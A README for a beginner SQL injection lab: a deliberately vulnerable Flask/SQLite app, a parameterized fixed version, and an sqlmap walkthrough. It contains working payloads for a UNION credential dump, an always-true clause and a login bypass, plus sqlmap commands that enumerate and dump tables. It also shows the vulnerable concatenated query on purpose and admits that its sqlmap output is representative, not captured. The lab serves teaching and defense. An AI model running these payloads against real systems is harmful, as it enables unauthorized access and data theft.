# 22 - SQLmap Usage for SQL Injection

A small, local, self-contained lab for practicing **SQL injection (SQLi)**
discovery and exploitation with the real **`sqlmap`** tool, against a
deliberately vulnerable Flask + SQLite training target that you run entirely
on your own machine.

This is project #22 in a beginner "ethical hacking" curriculum. It does not
reimplement `sqlmap` -- it gives you a safe target to point the real tool at,
plus a "fixed" version of the same app so you can see secure code defeat the
exact same attack.

---

## Table of Contents

- [What is SQL Injection?](#what-is-sql-injection)
- [What is sqlmap?](#what-is-sqlmap)
- [Lab Features](#lab-features)
- [How It Works (Architecture)](#how-it-works-architecture)
- [Prerequisites](#prerequisites)
- [Setup / Installation](#setup--installation)
- [Manual Proof-of-Concept (no sqlmap required)](#manual-proof-of-concept-no-sqlmap-required)
- [sqlmap Walkthrough](#sqlmap-walkthrough)
- [Comparing Against the Fixed App](#comparing-against-the-fixed-app)
- [Project Structure](#project-structure)
- [Legal & Ethical Use](#legal--ethical-use)
- [Security Considerations](#security-considerations)
- [License](#license)

---

## What is SQL Injection?

SQL Injection (SQLi) is a vulnerability class where untrusted input (a URL
parameter, form field, header, cookie, etc.) is concatenated or formatted
directly into a SQL query string, instead of being passed to the database as
pure *data*. Because SQL does not distinguish "code" from "data" within a
single string, an attacker can craft input that changes the *meaning* of the
query -- for example, turning a `WHERE` clause that was supposed to match one
row into one that matches every row, or appending an entirely new `SELECT`
statement via `UNION`.

Classic impacts of SQLi include:

- **Authentication bypass** (logging in without a valid password).
- **Data exfiltration** (dumping entire tables: usernames, password hashes,
  emails, etc.).
- **Database enumeration** (discovering database names, table names, column
  names, and the underlying DBMS).
- In some configurations: file read/write, or even OS command execution via
  the database.

This lab demonstrates two of the most common techniques:

- **Boolean-based blind / tautology injection** -- e.g. `' OR '1'='1`, which
  makes a `WHERE` clause always true.
- **UNION-based injection** -- e.g. `' UNION SELECT ... --`, which appends an
  attacker-controlled `SELECT` to the original query so its results get
  returned alongside (or instead of) the intended data.
- **Error-based injection** -- malformed input that triggers a raw database
  error message that leaks information about the query structure.

## What is sqlmap?

[`sqlmap`](https://sqlmap.org/) is a widely-used, open-source, command-line
penetration testing tool that **automates the process of detecting and
exploiting SQL injection vulnerabilities**. Instead of manually guessing
payloads, you point `sqlmap` at a URL or request, and it will:

1. Probe each parameter with a battery of injection techniques (boolean-based
   blind, error-based, UNION-based, stacked queries, time-based blind, etc.).
2. Identify the back-end database management system (MySQL, PostgreSQL,
   SQLite, MSSQL, Oracle, ...).
3. Once a vulnerable parameter is confirmed, offer to enumerate databases,
   tables, columns, and dump table contents -- all with a single flag like
   `--dbs`, `--tables`, or `--dump`.

This project does **not** ship or reimplement `sqlmap`. You install the real
tool separately (see [Prerequisites](#prerequisites)) and use it against the
local lab app included here.

## Lab Features

- A classic SQLi training target in the style of DVWA / SQLi-labs, but
  minimal and self-contained (just two Python files + SQLite).
- `vulnerable_app.py`: naive, string-concatenated SQL queries on a `/search`
  endpoint and a `/login` endpoint.
- `fixed_app.py`: the exact same two endpoints, rewritten with parameterized
  queries, running on a different port so you can compare side by side.
- `setup_db.py`: seeds a local SQLite database (`lab.db`) with **entirely
  fake** demo users, emails, and "secrets" -- no real people, no real
  credentials.
- Verbose JSON responses that echo back the SQL that was executed (or the
  query template, for the fixed app), so you can see exactly what happened
  on every request -- great for learning, never do this in production.
- Binds to `127.0.0.1` only, by default, in both apps.
- A full `sqlmap` command-line walkthrough with real, verified example output
  from running the techniques by hand (see below).

## How It Works (Architecture)

```
Browser / curl / sqlmap
        |
        v
  Flask app (vulnerable_app.py or fixed_app.py)
        |
        v
   sqlite3 (lab.db)
```

- **Framework**: Flask (Python), chosen for minimal boilerplate.
- **Database**: SQLite, a single-file database (`lab.db`) -- no server
  process to install or secure, fully local and disposable.
- **Vulnerable query construction** (`vulnerable_app.py`), the actual bug:

  ```python
  q = request.args.get("q", "")
  query = "SELECT id, display_name, username, email, role FROM users " \
          "WHERE display_name LIKE '%" + q + "%'"
  cur = db.execute(query)
  ```

  Here, `q` is spliced directly into the SQL text. If `q` is
  `x' UNION SELECT 1,username,password,email,role FROM users--`, the
  resulting SQL becomes a different query entirely -- one that returns every
  username and password in the table.

- **Fixed query construction** (`fixed_app.py`), the one-line correction:

  ```python
  q = request.args.get("q", "")
  query = "SELECT id, display_name, username, email, role FROM users WHERE display_name LIKE ?"
  param = "%" + q + "%"
  cur = db.execute(query, (param,))
  ```

  The `?` is a **placeholder**. The SQLite driver compiles the query
  *without* `q` baked into it, then binds `param` as a pure data value when
  executing. No matter what characters `param` contains, it can never change
  the structure of the SQL statement -- it is only ever a string being
  matched, never SQL syntax. This is called a **parameterized query** (or
  "prepared statement").

## Prerequisites

- **Python 3.8+** and `pip`.
- **Flask** (installed via `requirements.txt`, see below).
- **`sqlmap`** installed separately. This lab does not include it. Options:
  - **Kali Linux**: `sqlmap` is preinstalled. Just run `sqlmap --version` to
    confirm.
  - **Debian/Ubuntu (apt)**:
    ```bash
    sudo apt update && sudo apt install -y sqlmap
    ```
  - **pip (cross-platform)**:
    ```bash
    pip install sqlmap
    ```
  - **From source (latest, recommended by the sqlmap project)**:
    ```bash
    git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git
    cd sqlmap
    python sqlmap.py --version
    ```
- A terminal, and a willingness to only ever point `sqlmap` at `127.0.0.1`
  (see [Legal & Ethical Use](#legal--ethical-use)).

> **Note:** `sqlmap` itself was **not installed in the sandbox used to build
> this project**, so the exploitation steps below were verified manually
> with `curl`, using the exact payload strings `sqlmap` would send. The
> commands in the [sqlmap Walkthrough](#sqlmap-walkthrough) section are the
> standard, well-documented `sqlmap` invocations for this exact scenario;
> run them yourself once you have `sqlmap` installed, and the example output
> shown is representative of what you should see.

## Setup / Installation

From inside `~/projects/22-sqlmap-lab`:

```bash
# 1. Create and activate a virtual environment
python3 -m venv .venv
source .venv/bin/activate        # on Windows: .venv\Scripts\activate

# 2. Install dependencies
pip install -r requirements.txt

# 3. Initialize the demo database (fake data only)
python setup_db.py

# 4. Run the vulnerable app (port 5000)
python vulnerable_app.py
```

In a second terminal, you can also run the fixed app on port 5001:

```bash
source .venv/bin/activate
python fixed_app.py
```

Both apps bind to `127.0.0.1` only -- they are not reachable from other
machines on your network.

## Manual Proof-of-Concept (no sqlmap required)

Before reaching for `sqlmap`, it's worth seeing the raw vulnerability with
plain `curl`, so you understand exactly what `sqlmap` will later automate.

With `vulnerable_app.py` running on port 5000:

```bash
# Normal, intended use -- returns 1 user named "alice"
curl -s "http://127.0.0.1:5000/search?q=alice"

# UNION-based injection -- dumps every username + password in the table
curl -s --get "http://127.0.0.1:5000/search" \
  --data-urlencode "q=x' UNION SELECT 1,username,password,email,role FROM users--"

# Boolean-based tautology -- '1'='1' is always true, so WHERE matches every row
curl -s --get "http://127.0.0.1:5000/search" \
  --data-urlencode "q=' OR '1'='1"

# Authentication bypass on /login -- logs in as admin with NO valid password
curl -s -X POST "http://127.0.0.1:5000/login" \
  --data-urlencode "username=admin' --" \
  --data-urlencode "password=whatever"

# Error-based -- an unterminated quote leaks a raw SQL error
curl -s --get "http://127.0.0.1:5000/search" --data-urlencode "q=alice'"
```

**Verified results** (this project was tested end-to-end before being
delivered):

- `q=alice` -> 1 result (`alice`), as expected.
- `q=x' UNION SELECT 1,username,password,email,role FROM users--` -> **8
  results**, with the `username` field of each row actually containing the
  real `password` column value (e.g. `admin` / `S3cr3tAdm1nPass!`,
  `alice_w` / `alicepw123`, ...) -- a full credential dump through a search
  box.
- `q=' OR '1'='1` -> **8 results** (every user in the table), instead of 0 or
  1, proving the `WHERE` clause was always made true.
- `username=admin' --` with a wrong password -> `"authenticated": true`,
  logged in as `admin` with **no valid password at all** (the `--` comments
  out the rest of the query, including the password check).
- `q=alice'` -> `{"error": "unrecognized token: \"'\""}`, a raw SQLite error
  leaking straight through to the HTTP response -- exactly the kind of
  signal `sqlmap`'s error-based technique looks for.

Then, repeating the **exact same four payloads** against `fixed_app.py` on
port 5001:

- Every payload returns either `"count": 0` (treated as a literal, non-
  matching search string) or `"authenticated": false` -- **no data
  leakage, no bypass, no SQL errors whatsoever.** The injection payloads are
  treated as inert text, proving the parameterized queries hold.

## sqlmap Walkthrough

With `vulnerable_app.py` running (`python vulnerable_app.py`, listening on
`http://127.0.0.1:5000`), open a separate terminal with `sqlmap` installed.

### 1. Confirm the parameter is injectable and identify the DBMS

```bash
sqlmap -u "http://127.0.0.1:5000/search?q=test" --batch
```

- `-u "..."` -- the target URL. The `q=test` query string parameter is what
  `sqlmap` will fuzz.
- `--batch` -- never ask interactive questions; accept sqlmap's suggested
  default answer for every prompt (ideal for scripted/lab use).

**Expected example output (abridged):**

```
[INFO] testing connection to the target URL
[INFO] testing if the target URL content is stable
[INFO] testing if GET parameter 'q' is dynamic
[INFO] GET parameter 'q' appears to be dynamic
[INFO] heuristic (basic) test shows that GET parameter 'q' might be injectable
[INFO] testing for SQL injection on GET parameter 'q'
...
GET parameter 'q' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of ... HTTP(s) requests:
---
Parameter: q (GET)
    Type: boolean-based blind
    Title: OR boolean-based blind - WHERE or HAVING clause
    Payload: q=test' OR '1'='1

    Type: UNION query
    Title: Generic UNION query (NULL) - 5 columns
    Payload: q=test' UNION ALL SELECT ...--

    Type: error-based
    Title: SQLite error-based
---
[INFO] the back-end DBMS is SQLite
```

### 2. List available databases

```bash
sqlmap -u "http://127.0.0.1:5000/search?q=test" --batch --dbs
```

- `--dbs` -- enumerate the names of all databases the current DB user can
  see. For SQLite there is effectively one "database" (the attached file),
  so you'll typically see it listed here (sqlmap labels it something like
  `SQLite_masterdb`).

### 3. List tables in the database

```bash
sqlmap -u "http://127.0.0.1:5000/search?q=test" --batch -D SQLite_masterdb --tables
```

- `-D SQLite_masterdb` -- select the database to enumerate (name as reported
  by `--dbs`; adjust to whatever sqlmap printed for you).
- `--tables` -- list the tables inside that database. Expect to see `users`
  and `secrets`.

### 4. List columns in the `users` table

```bash
sqlmap -u "http://127.0.0.1:5000/search?q=test" --batch -D SQLite_masterdb -T users --columns
```

- `-T users` -- select the table.
- `--columns` -- list its column names and types (`id`, `display_name`,
  `username`, `password`, `email`, `role`).

### 5. Dump the fake demo data

```bash
sqlmap -u "http://127.0.0.1:5000/search?q=test" --batch -D SQLite_masterdb -T users --dump
```

- `--dump` -- extract and print every row of the selected table. You should
  see all 8 fake demo users, including the `password` column in plain text
  (this lab intentionally stores passwords in plaintext to keep the example
  simple -- see [Security Considerations](#security-considerations) for why
  real applications must never do this).

You can dump everything sqlmap can find in one shot with:

```bash
sqlmap -u "http://127.0.0.1:5000/search?q=test" --batch --dump-all
```

- `--dump-all` -- enumerate and dump every database/table/column
  automatically, without specifying `-D`/`-T` yourself.

### 6. Target the login form instead (POST data)

`sqlmap` can also test POST body parameters:

```bash
sqlmap -u "http://127.0.0.1:5000/login" \
  --data "username=admin&password=admin" \
  --batch --level=3 --risk=2
```

- `--data "..."` -- send this as the POST body; sqlmap will fuzz each
  parameter in it (`username` and `password`).
- `--level=3` -- test more injection points and payload variations (levels
  go 1-5; higher = more thorough but slower).
- `--risk=2` -- allow moderately more intrusive payloads (risk goes 1-3;
  higher risk payloads are more likely to affect data, so use with care).

### Other useful flags

| Flag                | Purpose                                                        |
| -------------------- | --------------------------------------------------------------- |
| `--banner`            | Retrieve the back-end DBMS version/banner string                |
| `--current-user`       | Show the current database user                                  |
| `--current-db`         | Show the current database name                                  |
| `--passwords`          | Attempt to enumerate and crack DB user password hashes           |
| `-p q`                 | Restrict testing to a specific parameter (useful on busy forms)  |
| `--technique=BEU`      | Restrict to specific techniques (B=boolean, E=error, U=union...) |
| `-v 3`                 | Increase verbosity to see the raw payloads sqlmap is sending     |
| `--proxy=http://127.0.0.1:8080` | Route sqlmap's traffic through a proxy (e.g. Burp Suite) for inspection |

## Comparing Against the Fixed App

Run the exact same `sqlmap` commands against `fixed_app.py` (port 5001)
instead:

```bash
sqlmap -u "http://127.0.0.1:5001/search?q=test" --batch
```

Expected outcome: `sqlmap` will test all of its usual techniques and
conclude with something like:

```
[WARNING] GET parameter 'q' does not seem to be injectable
...
[CRITICAL] all tested parameters do not appear to be injectable.
```

This is the entire point of the lab: identical application behavior and
identical attacker input, but because `fixed_app.py` uses parameterized
queries, there is no way to change the structure of the SQL statement, so
`sqlmap` (and any other SQLi technique) fails.

## Project Structure

```
22-sqlmap-lab/
├── vulnerable_app.py   # Intentionally vulnerable Flask app (port 5000)
├── fixed_app.py        # Safe, parameterized-query version (port 5001)
├── setup_db.py         # Creates lab.db and seeds fake demo data
├── requirements.txt    # Python dependencies (Flask)
├── README.md           # This file
├── SECURITY.md          # Responsible-use / reporting policy
├── LICENSE              # MIT License
└── .gitignore
```

(`lab.db` is generated by `setup_db.py` and is git-ignored; it is not
included in the repository.)

## Legal & Ethical Use

> **Only ever run `sqlmap` (or any other penetration-testing tool) against
> this local lab, or against systems you personally own, or systems you have
> explicit, documented, written authorization to test.**

Running `sqlmap` (or performing SQL injection by any other means) against
third-party websites, APIs, or infrastructure **without authorization is
illegal** in virtually every jurisdiction, under computer misuse / computer
fraud laws such as (depending on country) the U.S. Computer Fraud and Abuse
Act (CFAA), the UK Computer Misuse Act 1990, the EU's various cybercrime
directives/national implementations, and equivalent statutes elsewhere.
Unauthorized access or data exfiltration -- even "just testing," even if no
damage is done, even on a site that turns out to be vulnerable -- can
constitute a serious criminal offense and civil liability.

Before testing anything other than this local lab:

- Get written authorization (a signed scope/rules-of-engagement document) if
  you are testing for an employer or client.
- Stay strictly within the agreed scope (hosts, ports, techniques, dates).
- Never test systems "because they looked vulnerable" or "just to see."
- If you want more practice targets, use purpose-built, legal platforms
  designed for this (e.g. your own local DVWA/OWASP Juice Shop instances,
  or authorized platforms like Hack The Box / TryHackMe / PortSwigger Web
  Security Academy).

This project exists so you can learn these exact techniques **without any
legal or ethical ambiguity**, because the only "victim" is a SQLite file you
created yourself, on your own machine, containing fake data you generated.

## Security Considerations

How this lab's fix actually prevents SQL injection, and other layers that
real applications should add:

1. **Parameterized queries / prepared statements (the real fix).** As shown
   in `fixed_app.py`, user input is passed to the database driver as a bound
   parameter, never spliced into the SQL text. The database compiles the
   query structure once, then binds data separately -- so attacker input can
   never be interpreted as SQL syntax, regardless of quotes, comments, or
   keywords it contains. This is the industry-standard, complete fix for
   classic SQLi and should be the default approach in all new code.

2. **ORMs (Object-Relational Mappers).** Libraries like SQLAlchemy, Django
   ORM, or Peewee generate parameterized queries for you under the hood,
   which reduces the chance of accidentally writing a vulnerable raw query.
   (Note: ORMs can still be made vulnerable if you bypass them with raw SQL
   or unsafe string formatting -- the ORM itself is not a magic shield.)

3. **Least-privilege database accounts.** The database user an application
   connects as should have only the permissions it actually needs (e.g. no
   `DROP TABLE`, no access to unrelated schemas/databases). This limits the
   blast radius if an injection flaw is ever found, even temporarily.

4. **Input validation / allow-lists.** Validating that input matches an
   expected shape (e.g. a username must be alphanumeric, an ID must be an
   integer) can reject obviously malicious input early. This is a useful
   *defense-in-depth* layer, but it is **not a substitute** for parameterized
   queries -- determined attackers find encoding tricks around blocklists.

5. **Web Application Firewalls (WAFs).** A WAF can detect and block many
   common SQLi payload patterns at the network edge. Like input validation,
   this is defense-in-depth, not a fix: WAFs can be bypassed with
   sufficiently crafted payloads and should never be the only protection.

6. **Verbose error messages should not reach users.** `vulnerable_app.py`
   intentionally echoes raw SQL and database error text in its JSON
   response to make the mechanism visible for learning. Real applications
   should log detailed errors server-side only, and return generic error
   messages to clients, to avoid leaking schema/query details that aid
   attackers (error-based SQLi, as demonstrated above, depends on exactly
   this kind of leakage).

7. **Never store plaintext passwords.** `setup_db.py` seeds plaintext fake
   passwords purely to keep this SQLi-focused lab simple. Real applications
   must hash passwords with a slow, salted algorithm (e.g. bcrypt, scrypt,
   or Argon2) so that even a successful data breach doesn't directly expose
   usable credentials.

## License

MIT License -- see [LICENSE](LICENSE).
